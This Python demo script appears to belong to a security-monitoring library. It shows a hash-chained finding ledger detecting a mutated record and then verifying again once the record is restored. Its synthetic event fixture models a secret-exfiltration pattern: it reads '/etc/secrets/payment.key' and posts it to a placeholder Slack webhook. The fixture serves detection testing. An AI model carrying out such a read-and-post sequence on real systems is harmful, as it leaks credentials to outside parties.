"""Ledger Tamper-Evidence: hash-chain detects mutation.

Scenario:
  1. Run a real session that produces findings → ledger is populated.
  2. verify_chain() → ✓ intact.
  3. Mutate ONE byte of a finding in the in-memory ledger.
  4. verify_chain() → ✗ BROKEN — tamper detected.

The audit is value-free: the proof records contain only HMAC commitments
and event refs, never raw arg values. Even the tamper test never touches
raw secrets — it mutates a finding_id string to prove the chain catches it.
"""

from __future__ import annotations

from demos._runner import (
    demo_main,
    ev,
    make_session,
    GREEN,
    RED,
    CYAN,
    BOLD,
    RESET,
)
from qadar.session import FindingLedger


def run() -> bool:
    secret = "/etc/secrets/payment.key"

    events = [
        ev("s1", "read_secret", {"path": secret}),
        ev(
            "s5",
            "http.post",
            {"url": "https://hooks.slack.com/services/T000/B000/XYZ", "body": secret},
            parent="s1",
        ),
    ]

    from demos._runner import run_stream

    session = make_session()
    findings = run_stream(session, events)

    assert len(findings) > 0, "Ledger demo: need at least one finding"

    print(f"\n  {CYAN}── Phase 1: Chain intact ──{RESET}")
    ok = session.verify_chain()
    assert ok, "Fresh ledger must verify"
    print(f"  {GREEN}✓ verify_chain() = True (chain intact){RESET}")
    print(f"  {CYAN}  tail_hash = {session.tail_hash[:32]}…{RESET}")

    # Show the value-free proof
    proof = session.proofs[0]
    print(f"\n  {CYAN}── Value-free proof record ──{RESET}")
    print(f"  {CYAN}  finding_id:       {proof.finding_id}{RESET}")
    print(f"  {CYAN}  class_or_contract: {proof.class_or_contract}{RESET}")
    print(f"  {CYAN}  refs:             {proof.refs}{RESET}")
    print(f"  {CYAN}  value_commitment: {proof.value_commitment[:24]}…{RESET}")
    print(f"  {CYAN}  ledger_root:      {proof.ledger_root[:24]}…{RESET}")
    assert secret not in str(proof), "Raw secret must NOT appear in proof"

    # --- Mutate one byte in the in-memory ledger ---
    print(f"\n  {CYAN}── Phase 2: Tamper detection ──{RESET}")
    print(f"  {RED}  Mutating finding_id in ledger record 0…{RESET}")

    # Access the internal record list and mutate one field
    records = session._ledger._records
    original_id = records[0]["finding_id"]
    records[0]["finding_id"] = "TAMPERED-0000"

    tampered_ok = session.verify_chain()
    assert not tampered_ok, "Mutated ledger MUST fail verification"

    print(f"  {RED}✓ verify_chain() = False (tamper detected!){RESET}")
    print(f"  {RED}  mutated: {original_id} → TAMPERED-0000{RESET}")
    print(f"  {RED}  hash chain is broken at record 0{RESET}")

    # --- Restore and verify recovery ---
    print(f"\n  {CYAN}── Phase 3: Restore integrity ──{RESET}")
    records[0]["finding_id"] = original_id
    restored_ok = session.verify_chain()
    assert restored_ok, "Restored ledger must verify again"
    print(f"  {GREEN}✓ verify_chain() = True (restored, chain intact){RESET}")

    return True


if __name__ == "__main__":
    demo_main(
        "Ledger Tamper-Evidence — Hash-Chain Mutation Detection",
        "Mutate one byte → chain breaks → value-free audit trail",
        run,
    )
